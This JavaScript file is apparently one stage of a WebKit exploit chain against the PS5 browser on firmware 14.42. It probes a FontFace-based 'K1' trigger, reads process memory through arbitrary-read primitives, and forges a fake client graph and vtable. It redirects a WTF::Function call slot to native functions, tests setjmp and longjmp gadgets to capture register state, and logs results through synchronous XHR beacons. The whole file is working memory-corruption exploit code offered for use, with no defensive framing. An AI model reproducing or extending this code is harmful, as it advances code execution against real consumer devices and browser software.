// Probe v10 diagnostics for the K1 trigger (PS5 14.42). Loaded after
// k1-locate-v7.js and before k1-test-v8.js. This file makes no libc call.
// - k1_attr_probe(face): FontFace.sizeAdjust exposure and setter parse check.
// - k1_sync_mark(tag, data): synchronous XHR beacon to /beacon/<tag>. It
//   returns before the next native call, so the host log keeps the mark if
//   that call kills the WebProcess (sendBeacon can be dropped on a crash).
// - k1_do_fire(kind): one trigger call through k1_fire_attr. Every step calls
//   this helper, so the setjmp step and the longjmp step use the same JS stack
//   depth.
// - k1_cf_counts(cf): P45 read of CF+0x60 (m_clients op count) and CF+0x64
//   (m_clients max count). iterateClients calls computeSize() first, which
//   writes op=0 and max=2*size; the set step loop writes op=1 for one client.
// - k1_diag_make(env): step helpers for the live CF+0x58 graph. All steps use
//   the real fake client vtable (fr_fake_client_vt), never a stage copy.
//   Callable wrapper W = backing + K1_STAGE_GRAPH + 0x400. The stage area
//   W..W+0xc7 holds the callable head and then the FreeBSD jmp_buf (+0 rip,
//   +8 rbx, +0x10 rsp, +0x18 rbp, +0x20..+0x38 r12..r15, +0x40 fpucw,
//   +0x44 mxcsr, +0x48.. saved sigset). Its fake vtable is at backing +
//   K1_STAGE_GRAPH + 0x600: slot0/slot1 = stub, slot2 (offset 0x10, the
//   WTF::Function CallableWrapperBase::call slot) = the chosen callee.
//   The graph keeps graph+0xb0 = W - 1: the WeakPtr that
//   WeakHashSet::forEach builds refs the WeakPtrImpl at graph+0xb0 once, so
//   the observer m_callback word at graph+0xb0 equals W during the callback.
//   relayRef(kind): callee = real CSSFontFaceSet::ref (client vtable slot 6).
//     A hit runs observer() -> Function::call -> ref(rdi=W) and moves the u32
//     at W+0x10 from 0x21 to 0x22. Signals in the POST mark: arg10 (0x22 =
//     relay works), c28 (fake client m_refCount at graph+0x28), g78/g7c (fake
//     m_fontModifiedObservers op/max: 512 -> 2 and 0 -> 1 when forEach ran),
//     cfOp/cfMax (1/2 when iterateClients ran over one client).
//   setjmpTest(kind, sjAddr): callee = candidate setjmp (rdi = W).
//   longjmpTest(kind, ljAddr): callee = candidate longjmp (rdi = W), same
//     kind and same helper as setjmpTest; W keeps the jmp_buf from setjmpTest.
//   probeVt(kind, tag, s4, s6, s7): fallback bisect with a stage vtable copy.
const K1_DISPLAY_VALUES = ['block', 'swap'];
const K1_UR_VALUES = ['U+0-10FFFF', 'U+1-10FFFE'];
const K1_CALLABLE_OFF = 0x400;
const K1_CALLABLE_VT_OFF = 0x600;
const K1_FAKE_ARG_INIT = 0x21;
let k1_display_toggle = 0;
let k1_ur_toggle = 0;

function k1_fire_attr(kind) {
  if (kind === 'sa') {
    k1_adjust_toggle ^= 1;
    k1_target_face.sizeAdjust = K1_SIZE_ADJUST[k1_adjust_toggle];
  } else if (kind === 'display') {
    k1_display_toggle ^= 1;
    k1_target_face.display = K1_DISPLAY_VALUES[k1_display_toggle];
  } else {
    k1_ur_toggle ^= 1;
    k1_target_face.unicodeRange = K1_UR_VALUES[k1_ur_toggle];
  }
}

function k1_err_text(e) {
  return String((e && e.name) || e) + ':' + String((e && e.message) || '').slice(0, 60);
}

function k1_do_fire(kind) {
  try {
    k1_fire_attr(kind);
    return 'ok';
  } catch (e) {
    return k1_err_text(e);
  }
}

function k1_sync_mark(tag, data) {
  try {
    const x = new XMLHttpRequest();
    x.open('POST', '/beacon/' + tag, false);
    x.setRequestHeader('Content-Type', 'text/plain');
    x.send(String(data));
  } catch (e) {}
}

function k1_cf_counts(cf) {
  fr_cache.clear();
  const b = fr_read_memory(cf + 0x60, 8, 'K1-CF-COUNTS-READ');
  return { op: rd_u32(b, 0), max: rd_u32(b, 4) };
}

function k1_attr_probe(face) {
  const hasSA = 'sizeAdjust' in face ? 1 : 0;
  let saThrow = 'none';
  try {
    face.sizeAdjust = 'zzz';
    saThrow = 'no-throw';
  } catch (e) {
    saThrow = String((e && e.name) || e).slice(0, 40);
  }
  let saBack = '';
  try {
    saBack = String(face.sizeAdjust);
  } catch (e) {
    saBack = 'ERR';
  }
  if (saThrow === 'no-throw') {
    try {
      delete face.sizeAdjust;
    } catch (e) {}
  }
  fr_log(
    'MEASURE-K1-ATTR',
    'hasSA=' + hasSA +
      '|throw=' + saThrow +
      '|back=' + saBack +
      '|hasDisplay=' + ('display' in face ? 1 : 0) +
      '|hasUR=' + ('unicodeRange' in face ? 1 : 0),
  );
  return hasSA;
}

function k1_diag_make(env) {
  const stageView = env.stageView;
  const stageRaw = env.stageRaw;
  const backing = env.backing;
  const vt = env.vt;
  const cf = env.cf;
  const g = K1_STAGE_GRAPH;
  const wOff = g + K1_CALLABLE_OFF;
  const vOff = g + K1_CALLABLE_VT_OFF;
  const callable = backing + wOff;
  const callableVt = backing + vOff;
  // Empty function stub: vt - 0x31971c8 is an empty slot of the client vtable.
  const stub = vt - 0x31971c8;
  if (!fr_is_module_like(stub)) throw new Error('K1_RET_STUB');
  fr_log('MEASURE-K1-VT-PRE', 'addr=' + hex64(fr_fake_client_vt) + '|cycles=' + fr_stage);
  const fvtRaw = fr_read_memory(fr_fake_client_vt, 0x40, 'K1-PROBE-VT-RAW');
  const fSlots = [];
  for (let i = 0; i < 8; i++) fSlots.push(rd_u64(fvtRaw, i * 8));
  const clientRef = fSlots[6];
  const clientDeref = fSlots[7];
  if (!fr_is_module_like(clientRef) || !fr_is_module_like(clientDeref)) throw new Error('K1_CLIENT_SLOTS');
  fr_log(
    'MEASURE-K1-VT',
    'stub=' + offhex(stub - vt) +
      '|s4=' + offhex(fSlots[4] - vt) +
      '|s6=' + offhex(clientRef - vt) +
      '|s7=' + offhex(clientDeref - vt) +
      '|W=' + hex64(callable) +
      '|WVT=' + hex64(callableVt) +
      '|cycles=' + fr_stage,
  );

  const wipeW = () => {
    for (let i = 0; i < 0xc8; i++) stageRaw[wOff + i] = 0;
  };
  const setVtSlot = (fn) => {
    k1_w64(stageView, vOff, stub);
    k1_w64(stageView, vOff + 8, stub);
    k1_w64(stageView, vOff + 0x10, fn);
  };
  const packReal = () => {
    k1_pack_graph(stageView, backing, cf + 0xa0, callable);
    k1_w64(stageView, g + 0x18, fr_fake_client_vt);
  };
  const post = (tag, name, d) => {
    fr_log(name, d);
    k1_sync_mark(tag, d);
  };

  const relayRef = (kind) => {
    wipeW();
    setVtSlot(clientRef);
    stageView.setUint32(wOff + 0x10, K1_FAKE_ARG_INIT, true);
    k1_w64(stageView, wOff, callableVt);
    packReal();
    k1_sync_mark('K1-SYNC-1', 'step=1|relay-ref|kind=' + kind + '|W=' + hex64(callable) + '|cycles=' + fr_stage);
    const err = k1_do_fire(kind);
    const c28 = stageView.getUint32(g + 0x28, true);
    const arg10 = stageView.getUint32(wOff + 0x10, true);
    const g78 = stageView.getUint32(g + 0x78, true);
    const g7c = stageView.getUint32(g + 0x7c, true);
    const gb0 = k1_read_stage_qword(stageView, g + 0xb0);
    const cnt = k1_cf_counts(cf);
    const d =
      'step=1|relay-ref|kind=' + kind +
      '|arg10=0x' + hex32(arg10) +
      '|c28=0x' + hex32(c28) +
      '|g78=' + g78 +
      '|g7c=' + g7c +
      '|gb0ok=' + (gb0 === callable - 1 ? 1 : 0) +
      '|cfOp=' + cnt.op +
      '|cfMax=' + cnt.max +
      '|err=' + err +
      '|cycles=' + fr_stage;
    post('K1-POST-1', 'MEASURE-K1-RELAY-REF', d);
    return { ok: arg10 === K1_FAKE_ARG_INIT + 1 };
  };

  const setjmpTest = (kind, sjAddr) => {
    wipeW();
    setVtSlot(sjAddr);
    k1_w64(stageView, wOff, callableVt);
    packReal();
    k1_sync_mark('K1-SYNC-2', 'step=2|setjmp|kind=' + kind + '|sj=' + hex64(sjAddr) + '|W=' + hex64(callable) + '|cycles=' + fr_stage);
    const err = k1_do_fire(kind);
    const q = [];
    for (let i = 0; i < 9; i++) q.push(k1_read_stage_qword(stageView, wOff + i * 8));
    const cw = stageView.getUint16(wOff + 0x40, true);
    const mx = stageView.getUint16(wOff + 0x44, true);
    const ok = k1_sj_ok(q[0], q[2], cw, mx) ? 1 : 0;
    const c28 = stageView.getUint32(g + 0x28, true);
    const cnt = k1_cf_counts(cf);
    const d =
      'step=2|setjmp|kind=' + kind +
      '|rip=' + hex64(q[0]) +
      '|rbx=' + hex64(q[1]) +
      '|rsp=' + hex64(q[2]) +
      '|rbp=' + hex64(q[3]) +
      '|r12=' + hex64(q[4]) +
      '|r13=' + hex64(q[5]) +
      '|r14=' + hex64(q[6]) +
      '|r15=' + hex64(q[7]) +
      '|q8=' + hex64(q[8]) +
      '|cw=0x' + hex32(cw) +
      '|mx=0x' + hex32(mx) +
      '|c28=0x' + hex32(c28) +
      '|cfOp=' + cnt.op +
      '|cfMax=' + cnt.max +
      '|ok=' + ok +
      '|err=' + err +
      '|cycles=' + fr_stage;
    post('K1-POST-2', 'MEASURE-K1-SJ', d);
    return { ok: ok === 1, rip: q[0], rsp: q[2], cw: cw, mx: mx };
  };

  const longjmpTest = (kind, ljAddr) => {
    // Keep the jmp_buf at W from setjmpTest; restore only the wrapper head.
    const sjRip = k1_read_stage_qword(stageView, wOff);
    const sjRsp = k1_read_stage_qword(stageView, wOff + 0x10);
    setVtSlot(ljAddr);
    k1_w64(stageView, wOff, callableVt);
    packReal();
    fr_log(
      'MEASURE-K1-LJ-PRE',
      'step=3|longjmp|kind=' + kind +
        '|lj=' + hex64(ljAddr) +
        '|rip=' + hex64(sjRip) +
        '|rsp=' + hex64(sjRsp) +
        '|cycles=' + fr_stage,
    );
    k1_sync_mark('K1-SYNC-3', 'step=3|longjmp|kind=' + kind + '|lj=' + hex64(ljAddr) + '|cycles=' + fr_stage);
    const err = k1_do_fire(kind);
    const c28 = stageView.getUint32(g + 0x28, true);
    const cnt = k1_cf_counts(cf);
    const d =
      'step=3|longjmp|kind=' + kind +
      '|returned=1' +
      '|c28=0x' + hex32(c28) +
      '|cfOp=' + cnt.op +
      '|cfMax=' + cnt.max +
      '|err=' + err +
      '|cycles=' + fr_stage;
    post('K1-POST-3', 'MEASURE-K1-LJ-POST', d);
    return d;
  };

  const probeVt = (kind, tag, s4, s6, s7) => {
    for (let i = 0; i < 8; i++) k1_w64(stageView, vOff + i * 8, stub);
    if (s4) k1_w64(stageView, vOff + 0x20, s4);
    if (s6) k1_w64(stageView, vOff + 0x30, s6);
    if (s7) k1_w64(stageView, vOff + 0x38, s7);
    k1_pack_graph(stageView, backing, cf + 0xa0, callable);
    k1_w64(stageView, g + 0x18, callableVt);
    k1_sync_mark('K1-SYNC-' + tag, 'probe=' + tag + '|kind=' + kind + '|cycles=' + fr_stage);
    const err = k1_do_fire(kind);
    const c28 = stageView.getUint32(g + 0x28, true);
    const cnt = k1_cf_counts(cf);
    const d =
      'probe=' + tag +
      '|kind=' + kind +
      '|c28=0x' + hex32(c28) +
      '|cfOp=' + cnt.op +
      '|cfMax=' + cnt.max +
      '|err=' + err +
      '|cycles=' + fr_stage;
    post('K1-POST-' + tag, 'MEASURE-K1-PROBE', d);
    return d;
  };

  return { relayRef, setjmpTest, longjmpTest, probeVt, clientRef, clientDeref, callable };
}
